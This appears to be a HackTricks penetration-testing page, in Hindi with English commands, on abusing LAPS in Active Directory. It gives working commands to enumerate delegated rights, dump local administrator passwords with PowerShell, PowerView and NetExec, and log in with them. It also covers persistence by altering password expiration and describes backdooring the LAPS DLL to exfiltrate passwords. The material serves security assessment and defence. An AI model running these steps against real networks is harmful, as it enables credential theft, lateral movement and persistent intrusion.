# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

मूल्यांकन के दौरान आपको वर्तमान में **2 LAPS प्रकार** मिल सकते हैं:

- **लेगेसी Microsoft LAPS**: स्थानीय व्यवस्थापक पासवर्ड को **`ms-Mcs-AdmPwd`** में और समाप्ति समय को **`ms-Mcs-AdmPwdExpirationTime`** में संग्रहीत करता है।
- **Windows LAPS** (अप्रैल 2023 के अपडेट से Windows में अंतर्निहित): अब भी लेगेसी मोड का अनुकरण कर सकता है, लेकिन नेटिव मोड में यह **`msLAPS-*`** विशेषताओं का उपयोग करता है, और **पासवर्ड एन्क्रिप्शन**, **पासवर्ड इतिहास**, और डोमेन नियंत्रकों के लिए **DSRM पासवर्ड बैकअप** का समर्थन करता है।

LAPS को **स्थानीय व्यवस्थापक पासवर्ड** प्रबंधित करने के लिए डिज़ाइन किया गया है, जिससे वे डोमेन से जुड़े कंप्यूटरों पर **अद्वितीय, यादृच्छिक और बार-बार बदले जाने वाले** रहते हैं। यदि आप इन विशेषताओं को पढ़ सकते हैं, तो आम तौर पर आप प्रभावित होस्ट पर **स्थानीय व्यवस्थापक के रूप में प्रवेश कर सकते हैं**। कई परिवेशों में, दिलचस्प बात केवल पासवर्ड पढ़ना ही नहीं, बल्कि यह पता लगाना भी है कि पासवर्ड विशेषताओं तक पहुंच **किन लोगों को सौंपी गई थी**।

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>लेगेसी Microsoft LAPS विशेषताएँ

डोमेन के कंप्यूटर ऑब्जेक्ट में, लेगेसी Microsoft LAPS के कार्यान्वयन से दो विशेषताएँ जुड़ती हैं:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **सादा-पाठ व्यवस्थापक पासवर्ड**
- **`ms-Mcs-AdmPwdExpirationTime`**: **पासवर्ड समाप्ति समय**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPS विशेषताएँ

नेटिव Windows LAPS कंप्यूटर ऑब्जेक्ट में कई नई विशेषताएँ जोड़ता है:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: एन्क्रिप्शन सक्षम न होने पर JSON के रूप में संग्रहीत स्पष्ट-पाठ पासवर्ड ब्लॉब
- **`msLAPS-PasswordExpirationTime`**: निर्धारित समाप्ति समय
- **`msLAPS-EncryptedPassword`**: एन्क्रिप्ट किया गया वर्तमान पासवर्ड
- **`msLAPS-EncryptedPasswordHistory`**: एन्क्रिप्ट किया गया पासवर्ड इतिहास
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: डोमेन नियंत्रकों के लिए एन्क्रिप्ट किया गया DSRM पासवर्ड डेटा
- **`msLAPS-CurrentPasswordVersion`**: GUID-आधारित संस्करण ट्रैकिंग, जिसका उपयोग नए रोलबैक-पहचान तर्क द्वारा किया जाता है (Windows Server 2025 फ़ॉरेस्ट स्कीमा)

जब **`msLAPS-Password`** पढ़ा जा सकता है, तो इसका मान एक JSON ऑब्जेक्ट होता है, जिसमें खाता नाम, अपडेट समय और स्पष्ट-पाठ पासवर्ड शामिल होते हैं, उदाहरण के लिए:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>जाँचें कि क्या सक्रिय है

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>LAPS पासवर्ड तक पहुंच

आप **कच्ची LAPS नीति डाउनलोड** `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` से कर सकते हैं और फिर **`Parse-PolFile`** का उपयोग [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) पैकेज से इसे इस्तेमाल करके इस फ़ाइल को मानव-पठनीय फ़ॉर्मेट में बदल सकते हैं।

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>पुराने Microsoft LAPS PowerShell cmdlets

यदि पुराना LAPS मॉड्यूल इंस्टॉल है, तो आमतौर पर निम्नलिखित cmdlets उपलब्ध होते हैं:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Windows LAPS PowerShell कमांडलेट

Windows LAPS में मूल रूप से एक नया PowerShell मॉड्यूल और नए cmdlets शामिल हैं:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

यहाँ कुछ परिचालन संबंधी विवरण महत्वपूर्ण हैं:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** स्वचालित रूप से **पुराने LAPS**, **सादे टेक्स्ट वाले Windows LAPS**, और **एन्क्रिप्टेड Windows LAPS** को संभालता है।
- यदि पासवर्ड एन्क्रिप्टेड है और आप उसे **पढ़** सकते हैं, लेकिन **डिक्रिप्ट** नहीं कर सकते, तो cmdlet **`Source`**, **`DecryptionStatus`** जैसी मेटाडेटा लौटाता है, और **`AuthorizedDecryptor`** भी, भले ही वह सादा टेक्स्ट पासवर्ड न लौटा सके।
- **एन्क्रिप्टेड Windows LAPS** में, **पढ़ने की अनुमति** और **डिक्रिप्ट करने की अनुमति** **अलग-अलग नियंत्रण** हैं। OU / ऑब्जेक्ट तक पढ़ने की पहुँच होने का यह मतलब अपने-आप नहीं है कि आप **`msLAPS-EncryptedPassword`** को डिक्रिप्ट कर सकते हैं।
- **पासवर्ड इतिहास** केवल तभी उपलब्ध होता है जब **Windows LAPS एन्क्रिप्शन** सक्षम हो।
- डोमेन कंट्रोलर पर, लौटाया गया स्रोत **`EncryptedDSRMPassword`** हो सकता है।

आकलन के दौरान यह उपयोगी होता है, क्योंकि **`AuthorizedDecryptor`** फ़ील्ड बताता है कि ब्लॉब को **किस उपयोगकर्ता या समूह के लिए एन्क्रिप्ट किया गया था**; इससे अक्सर पासवर्ड पढ़ने में विफलता विशेषाधिकार-वृद्धि के नए लक्ष्य की ओर ले जाती है।

### PowerView / LDAP

यह पता लगाने के लिए **PowerView** का भी उपयोग किया जा सकता है कि **कौन पासवर्ड पढ़ सकता है और उसे पढ़ सकता है**:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

यदि **`msLAPS-Password`** पढ़ा जा सकता है, तो लौटाए गए JSON को पार्स करें और पासवर्ड के लिए **`p`** तथा प्रबंधित स्थानीय एडमिन खाते के नाम के लिए **`n`** निकालें।

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

यह **`n`** फ़ील्ड नए डिप्लॉयमेंट में महत्वपूर्ण है, क्योंकि **Windows LAPS का स्वचालित खाता प्रबंधन** , अंतर्निहित **`Administrator`** के बजाय **कस्टम खाते** को लक्षित कर सकता है, और नए **Windows 11 24H2 / Windows Server 2025** सिस्टम उस खाते का नाम **रैंडम** भी कर सकते हैं।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / रिमोट टूलिंग

आधुनिक टूलिंग पुराने Microsoft LAPS और Windows LAPS, दोनों का समर्थन करती है।

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- NetExec के नए **NetExec** बिल्ड **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`**, और **`msLAPS-EncryptedPassword`** का समर्थन करते हैं।
- Linux से **`pyLAPS`** अब भी **पुराने Microsoft LAPS** के लिए उपयोगी है, लेकिन यह केवल **`ms-Mcs-AdmPwd`** को लक्षित करता है।
- **`LAPS4LINUX`**, **`dpapi-ng`**-आधारित टूलिंग और हाल के **NetExec** वर्कफ़्लो जैसे नए क्रॉस-प्लेटफ़ॉर्म टूल, गैर-Windows होस्ट से भी **नेटिव Windows LAPS** को संभाल सकते हैं।
- यदि परिवेश **एन्क्रिप्टेड Windows LAPS** का उपयोग करता है, तो केवल LDAP रीड पर्याप्त नहीं है; आपको **अधिकृत डिक्रिप्टर** (या समकक्ष डिक्रिप्शन सामग्री, जैसे ऑफ़लाइन डोमेन DPAPI-NG रूट की सामग्री) भी होना चाहिए।<sup>[[5]](#references)</sup>
- **Windows 11 24H2 / Windows Server 2025** पर, यह न मानें कि प्रबंधित लोकल एडमिन हमेशा **`Administrator`** ही होगा। स्वचालित खाता प्रबंधन एक कस्टम खाता बना सकता है और वैकल्पिक रूप से उसका नाम रैंडमाइज़ कर सकता है, इसलिए बड़े पैमाने पर **`--laps`** का उपयोग करने से पहले **`n`** / **`Account`** के ज़रिए खाते का नाम पता करें।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>डायरेक्टरी सिंक्रनाइज़ेशन का दुरुपयोग

यदि आपके पास हर कंप्यूटर ऑब्जेक्ट पर सीधे पढ़ने की पहुँच के बजाय डोमेन-स्तर के **डायरेक्टरी सिंक्रनाइज़ेशन** अधिकार हैं, तो भी LAPS उपयोगी हो सकता है।

**`DS-Replication-Get-Changes`** के साथ **`DS-Replication-Get-Changes-In-Filtered-Set`** या **`DS-Replication-Get-Changes-All`** के संयोजन का उपयोग सिंक्रनाइज़ करने के लिए किया जा सकता है **गोपनीय / RODC-फ़िल्टर किए गए** एट्रिब्यूट, जैसे पुराना **`ms-Mcs-AdmPwd`**। BloodHound इसे **`SyncLAPSPassword`** के रूप में मॉडल करता है। प्रतिकृति-अधिकारों की पृष्ठभूमि के लिए [DCSync](dcsync.md) देखें।

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) कई फ़ंक्शन्स के ज़रिए LAPS की गणना को आसान बनाता है।<sup>[[6]](#references)</sup>\
इनमें से एक है **`ExtendedRights`** को पार्स करके **LAPS सक्षम सभी कंप्यूटरों** का पता लगाना। इससे उन **समूहों** का खास तौर पर पता चलता है जिन्हें **LAPS पासवर्ड पढ़ने का अधिकार सौंपा गया है**; इनमें अक्सर संरक्षित समूहों के उपयोगकर्ता होते हैं।\
डोमेन से **कंप्यूटर जोड़ने** वाले **खाते** को उस होस्ट पर `All Extended Rights` मिलते हैं, और यह अधिकार उस **खाते** को **पासवर्ड पढ़ने** की क्षमता देता है। गणना से ऐसा उपयोगकर्ता खाता सामने आ सकता है जो किसी होस्ट पर LAPS पासवर्ड पढ़ सकता है। इससे हमें ऐसे **विशिष्ट AD उपयोगकर्ताओं को निशाना बनाने** में मदद मिल सकती है जो LAPS पासवर्ड पढ़ सकते हैं।

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>NetExec / CrackMapExec से LAPS पासवर्ड डंप करना

यदि आपके पास इंटरैक्टिव PowerShell नहीं है, तो LDAP के ज़रिए दूरस्थ रूप से इस विशेषाधिकार का दुरुपयोग कर सकते हैं:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

यह उन सभी LAPS सीक्रेट्स को डंप करता है जिन्हें उपयोगकर्ता पढ़ सकता है, जिससे आप किसी दूसरे लोकल एडमिनिस्ट्रेटर पासवर्ड के साथ नेटवर्क में आगे बढ़ सकते हैं।

## <span class="translation-source-anchor" id="using-laps-password"></span>LAPS पासवर्ड का उपयोग

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS दृढ़ता

### <span class="translation-source-anchor" id="expiration-date"></span>समाप्ति तिथि

एडमिन बनने के बाद, **पासवर्ड प्राप्त करना** और **समाप्ति तिथि को भविष्य में सेट करके** किसी मशीन को अपना **पासवर्ड** **अपडेट करने से** **रोकना** संभव है।

पुराना Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

नेटिव Windows LAPS इसके बजाय **`msLAPS-PasswordExpirationTime`** का उपयोग करता है:

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> यदि कोई **व्यवस्थापक** **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** का उपयोग करता है, तो पासवर्ड फिर भी बदल जाएगा, या यदि **नीति के अनुसार आवश्यक अवधि से अधिक समय तक पासवर्ड की समाप्ति को अनुमति न दें** सक्षम है।

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>नए Windows LAPS में स्नैपशॉट रोलबैक की चेतावनी

पुरानी स्नैपशॉट / इमेज रोलबैक तरकीबें हाल के **Windows LAPS** परिनियोजनों के विरुद्ध **कम भरोसेमंद** हैं। **Windows 11 24H2 / Windows Server 2025** पर, यदि फ़ॉरेस्ट स्कीमा में **`msLAPS-CurrentPasswordVersion`** (**Windows Server 2025 फ़ॉरेस्ट स्कीमा**) शामिल है, तो क्लाइंट स्थानीय रूप से कैश किए गए GUID की तुलना AD में संग्रहीत मान से करता है और रोलबैक से **असंगत स्थिति** बनने पर **पासवर्ड तुरंत बदल देता है**।

व्यवहार में, इसका अर्थ है कि स्नैपशॉट-आधारित स्थायित्व या पुराने ज्ञात स्थानीय व्यवस्थापक पासवर्ड को फिर से सक्रिय करने के प्रयास जल्दी निष्फल हो सकते हैं, और अगले सामान्य समाप्ति समय तक नहीं टिकेंगे।<sup>[[2]](#references)</sup>

यह सुरक्षा केवल **AD-समर्थित Windows LAPS** पर लागू होती है और फिर भी इस पर निर्भर करती है कि वापस लौटाई गई मशीन **AD से दोबारा प्रमाणित** हो सके। यदि मशीन अब AD से संपर्क नहीं कर सकती, तो **पासवर्ड इतिहास** या **AD बैकअप तक पहुँच** शायद अब भी काम आ सकती है।

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>स्वचालित खाता प्रबंधन में छेड़छाड़ की चेतावनी

जब **स्वचालित खाता प्रबंधन** सक्षम होता है, तो Windows LAPS प्रबंधित स्थानीय व्यवस्थापक खाते के जीवनचक्र का स्वामी होता है। उस खाते का नाम बदलने, पुनः कॉन्फ़िगर करने या अन्यथा उसमें छेड़छाड़ करने के अप्रत्याशित प्रयासों को **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** के साथ अस्वीकार किया जा सकता है, इसलिए प्रबंधित LAPS खाते को चुपचाप संशोधित करने पर निर्भर स्थायित्व नए एंडपॉइंट पर कम भरोसेमंद है।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>AD बैकअप से पुराने पासवर्ड पुनर्प्राप्त करना

जब **Windows LAPS एन्क्रिप्शन + पासवर्ड इतिहास** सक्षम होता है, तो माउंट किए गए AD बैकअप रहस्यों का एक अतिरिक्त स्रोत बन सकते हैं। यदि आप माउंट किए गए AD स्नैपशॉट तक पहुँच सकते हैं और **पुनर्प्राप्ति मोड** का उपयोग कर सकते हैं, तो लाइव DC से संपर्क किए बिना पुराने संग्रहीत पासवर्ड पूछ सकते हैं।<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

यह मुख्य रूप से **AD बैकअप की चोरी**, **ऑफ़लाइन फ़ोरेंसिक के दुरुपयोग** या **आपदा-पुनर्प्राप्ति मीडिया तक पहुँच** के दौरान प्रासंगिक है।

### <span class="translation-source-anchor" id="backdoor"></span>बैकडोर

पुराने Microsoft LAPS का मूल स्रोत कोड [यहाँ](https://github.com/GreyCorbel/admpwd) मिल सकता है, इसलिए कोड में बैकडोर डालना संभव है (उदाहरण के लिए `Get-AdmPwdPassword` मेथड के भीतर, `Main/AdmPwd.PS/Main.cs` में), जो किसी तरह **नए पासवर्ड बाहर भेजे या उन्हें कहीं संग्रहीत करे**।

फिर नया `AdmPwd.PS.dll` कंपाइल करें और उसे मशीन पर `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` में अपलोड करें (और संशोधन समय बदलें)।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft LAPS का परिचय – स्थानीय व्यवस्थापक पासवर्ड समाधान](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows Server Active Directory के लिए Windows LAPS स्कीमा और अधिकार एक्सटेंशन](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Windows LAPS और Windows Server Active Directory के साथ शुरुआत करें](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS खाता प्रबंधन मोड](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0 की आंतरिक कार्यप्रणाली - XPN Infosec ब्लॉग](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
